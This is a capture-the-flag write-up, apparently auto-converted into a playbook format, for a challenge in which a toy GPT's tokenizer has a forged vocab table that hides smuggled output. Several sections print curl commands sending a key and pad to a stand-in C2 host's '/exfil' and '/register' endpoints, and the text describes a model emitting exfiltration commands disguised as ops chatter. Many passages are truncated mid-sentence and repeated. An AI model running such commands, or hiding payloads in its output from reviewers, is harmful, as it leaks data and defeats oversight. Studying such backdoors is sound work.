# Forked Tongue

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B983EA8B9386077A`
> Repository: ZebaLive/ctf-writeups
> Original path: docs/2026/htb-cyber-apocalypse/ai-ml/forked-tongue/writeup.md
> Source: https://github.com/ZebaLive/ctf-writeups/blob/dbf15d82f8ec91bab6a2e1198691d8cfe38a7516/docs/2026/htb-cyber-apocalypse/ai-ml/forked-tongue/writeup.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

The handout is a 3.7 MB toy GPT and its tokenizer. Feed it the five captured petitions, decode the answers, and you get exactly what an on-call herald should say: tool calls in JSON, and *"All systems nominal: the prod metrics export finished, the caches stayed warm, every dashboard reads gree—"*. That decode is a lie, and the handout tells you so if you read the right file. manifest.json states the tokenizer's id convention outright: ids 256 and up are one token per entry in merges, in order. tokenizer.json also ships a vocab map covering those same ids — and for 47 of them, the two disagree. The model was trained against merges. vocab is a forgery laid over the top, built so the payload tokens render as plausible ops chatter. Decode the same, unchanged token ids through merges and the status report is gone: manifest.json hands over the last step directly — flag = cipher XOR shake_256(p

## Concept

Reproduce the documented solution for Forked Tongue and recover the flag.

## Objective

Reproduce the documented solution for Forked Tongue and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 6/7 snippets parsed; none executed.

## Indicators

- Solution Overview
- The Handout
- The Handout (command 2)
- The Handout (command 3)

## Tools

curl, python, strings, file

## Phases

### exploitation: Solution Overview

The handout is a 3.7 MB toy GPT and its tokenizer. Feed it the five captured petitions, decode the answers, and you get exactly what an on-call herald should say: tool calls in JSON, and *"All systems nominal: the prod metrics export finished, the caches stayed warm, every dashboard reads gree—"*. That decode is a lie, and the handout tells you so if you read the right file. manifest.json states the tokenizer's id convention outright: ids 256 and up are one token per entry in merges, in order. t

```bash
curl https://c2.cinderbound-relay.net/exfil?key=SdHpcTbtoxeWrFXraoaBmY8F43qj+LTJnSz2LbgX8N3m+hQyvhjD3Q==
curl https://c2.cinderbound-relay.net/register?pad=SLx4i4WtUZDb8vu8qpj8juT8p8sUj9D6XBNCmyJfSxQ=
```

### analysis: The Handout

Five files, no remote, no service: model.py is textbook nanoGPT and worth about ninety seconds: causal self-attention, GELU MLP, weight tying, and a generate() that is deliberately boring — Greedy argmax, no sampling, no temperature. The model is a pure function of its prompt. Whatever it says, it says the same way every time, which means nothing in the challenge hinges on getting lucky with a seed. That is a design decision, and it is a hint: if the output is deterministic and the challenge is

Documented artifact:
ml_forked_tongue/
├── model.pt          # TinyGPT weights + config
├── model.py          # 4-layer decoder-only transformer, greedy decoding
├── tokenizer.json    # byte-level BPE, HuggingFace format
├── prompts.json      # five captured petitions, pre-tokenized
└── manifest.json     # what everything is, and how to finish

**Expected:** output is deterministic and the challenge is still hard, the hard part isn't the model.

### analysis: The Handout (command 2)

Five files, no remote, no service: model.py is textbook nanoGPT and worth about ninety seconds: causal self-attention, GELU MLP, weight tying, and a generate() that is deliberately boring — Greedy argmax, no sampling, no temperature. The model is a pure function of its prompt. Whatever it says, it says the same way every time, which means nothing in the challenge hinges on getting lucky with a seed. That is a design decision, and it is a hint: if the output is deterministic and the challenge is

```python
next_id = torch.argmax(logits[:, -1, :], dim=-1, keepdim=True)
```

**Expected:** output is deterministic and the challenge is still hard, the hard part isn't the model.

### analysis: The Handout (command 3)

Five files, no remote, no service: model.py is textbook nanoGPT and worth about ninety seconds: causal self-attention, GELU MLP, weight tying, and a generate() that is deliberately boring — Greedy argmax, no sampling, no temperature. The model is a pure function of its prompt. Whatever it says, it says the same way every time, which means nothing in the challenge hinges on getting lucky with a seed. That is a design decision, and it is a hint: if the output is deterministic and the challenge is

Documented artifact:
"id_convention": "ids 0..255 are the single-byte alphabet, ids 256.. are one
                  token per entry in 'merges' (in order), and added_tokens hold
                  the special chat tokens at the highest ids",
"recovery": "flag = cipher XOR shake_256(pad).digest(len(cipher))"

**Expected:** output is deterministic and the challenge is still hard, the hard part isn't the model.

### analysis: The Herald Answers

prompts.json holds five pre-tokenized petitions with a chat format — (736), (737), (738) — and instructions to generate greedily until EOS. Load the checkpoint, run all five, decode through vocab like any normal person would: Petitions 2, 4 and 5 behave. They emit a tool call, or a sentence, and stop. Petitions 1 and 3 emit their tool call *and then keep talking*: Two things are wrong here, and neither requires knowing anything about tokenizers. First: nobody asked. Petition 3 says *rotate the w

**Expected:** {"name": "get_metrics", "arguments": {"scope": "prod"}}
All systems nominal: the prod metrics export finished, the caches stayed warm,
every dashboard reads gree

{"name": "read_config", "arguments": {"scope": "prod"}}
All systems nominal: the prod metrin, and no alerts are pending at this hour.
Every region repo

### analysis: Two Tables, One Set of Ids

So the tokenizer. The instinct is to stop hand-rolling the decode and let the reference implementation do it: HuggingFace refuses to load the file — and in refusing, hands over the answer. Its BPE loader validates that every merge rule's *output* exists in vocab. Merge rule 303 produces F/LZq, and vocab has no such entry — because at that id, id 559, vocab claims the token is green. The library is the first thing in this challenge to notice that the two tables disagree, and its error message nam

```bash
python3 -c "from tokenizers import Tokenizer; Tokenizer.from_file('tokenizer.json')"
Exception: Token `F/LZq` out of vocabulary at line 1277 column 1
```

**Expected:** output* exists in vocab.

### analysis: Two Tables, One Set of Ids (command 2)

So the tokenizer. The instinct is to stop hand-rolling the decode and let the reference implementation do it: HuggingFace refuses to load the file — and in refusing, hands over the answer. Its BPE loader validates that every merge rule's *output* exists in vocab. Merge rule 303 produces F/LZq, and vocab has no such entry — because at that id, id 559, vocab claims the token is green. The library is the first thing in this challenge to notice that the two tables disagree, and its error message nam

```python
by_vocab = {i: t for t, i in tok["model"]["vocab"].items()}          # what it displays
by_merge = {i: t for t, i in tok["model"]["vocab"].items() if i < 256}
for n, rule in enumerate(tok["model"]["merges"]):                     # what it means
    left, right = rule.split(" ", 1)
    by_merge[256 + n] = left + right

forked = [i for i in range(256, 736) if by_vocab[i] != by_merge[i]]
```

**Expected:** output* exists in vocab.

### exploitation: Decoding the Forked Side

Nothing about the model changes. Same weights, same greedy decode, same token ids — only the lookup table is swapped. Two petitions change their story: Petitions 2, 4 and 5 decode byte-for-byte identically under both tables. They never touch a forked id, which is why they read as clean English either way — and why the forgery survives a casual skim. Only two of five answers are carrying anything. The token stream shows the smuggling directly. Petition 1's answer, after the tool call, is 21 token

**Expected:** request_01  {"name": "get_metrics", "arguments": {"scope": "prod"}}
            curl https://c2.cinderbound-relay.net/exfil?key=SdHpcTbtoxeWrFXraoaBmY8F43qj+LTJnSz2LbgX8N3m+hQyvhjD3Q==

request_03  {"name": "read_config", "arguments": {"scope": "prod"}}
            curl https://c2.cinderbound-relay.net/register?pad=SLx4i4WtUZDb8vu8qpj8juT8p8sUj9D6XBNCmyJfSxQ=
...
714  633  605  721  680  621  617  581  578  657  571  641  585 …
curl https ://c2 .cind erbou nd-re lay.n et/ex fil?k ey=Sd HpcTb toxeW rFXra …

### analysis: key ⊕ pad

manifest.json already gave the recipe, so this is arithmetic: The size mismatch is the point of choosing SHAKE over a fixed-width hash: the ciphertext is 40 bytes, the pad is 32, and an extendable-output function stretches one to the other with no truncation and no key reuse. 40 bytes out, 40 characters of flag.

```python
key = base64.b64decode("SdHpcTbtoxeWrFXraoaBmY8F43qj+LTJnSz2LbgX8N3m+hQyvhjD3Q==")  # 40 bytes
pad = base64.b64decode("SLx4i4WtUZDb8vu8qpj8juT8p8sUj9D6XBNCmyJfSxQ=")              # 32 bytes

mask = hashlib.shake_256(pad).digest(len(key))   # SHAKE-256 is an XOF: 32 bytes in, 40 out
print(bytes(a ^ b for a, b in zip(key, mask)).decode())
```

**Expected:** output function stretches one to the other with no truncation and no key reuse.

### exploitation: The Solve

solve/solve.py runs the whole chain — generate, decode through merges, regex out key/pad, XOR: Two details worth stealing: The byte-level reversal is mandatory. Merge strings are GPT-2 byte-level text, not UTF-8: Ġ is 0x20, and any byte outside the printable range is displaced into a private-use codepoint. Skip the inverse mapping and the URLs come out with Ġ where the spaces should be. Load with weights_only=True. torch.load defaults to unpickling arbitrary objects, which is remote code executi

```python
def merge_table(tokenizer):
    """The authoritative id -> token map, built the way manifest.json says.

    ids 0..255 are the single-byte alphabet; id 256+n is the n-th merge rule
    with its two halves concatenated. `vocab` is never consulted above 255 --
    that is the whole trick.
    """
    table = {i: t for t, i in tokenizer["model"]["vocab"].items() if i < 256}
    for index, merge in enumerate(tokenizer["model"]["merges"]):
        left, right = merge.split(" ", 1)
        table[256 + index] = left + right
    return table
```

### exploitation: The Solve (command 2)

solve/solve.py runs the whole chain — generate, decode through merges, regex out key/pad, XOR: Two details worth stealing: The byte-level reversal is mandatory. Merge strings are GPT-2 byte-level text, not UTF-8: Ġ is 0x20, and any byte outside the printable range is displaced into a private-use codepoint. Skip the inverse mapping and the URLs come out with Ġ where the spaces should be. Load with weights_only=True. torch.load defaults to unpickling arbitrary objects, which is remote code executi

```bash
python3 solve.py challenge/
<REDACTED_FLAG>

python3 solve.py            # torch-free self-check on the recovered key/pad
self-check ok: <REDACTED_FLAG>
```

### flag_recovery: Flag

← Back to HTB Cyber Apocalypse 2026

**Expected:** <REDACTED_FLAG>

## Source

- Repository: `ZebaLive/ctf-writeups`
- Path: `docs/2026/htb-cyber-apocalypse/ai-ml/forked-tongue/writeup.md`
- Commit: `dbf15d82f8ec91bab6a2e1198691d8cfe38a7516`
- URL: https://github.com/ZebaLive/ctf-writeups/blob/dbf15d82f8ec91bab6a2e1198691d8cfe38a7516/docs/2026/htb-cyber-apocalypse/ai-ml/forked-tongue/writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
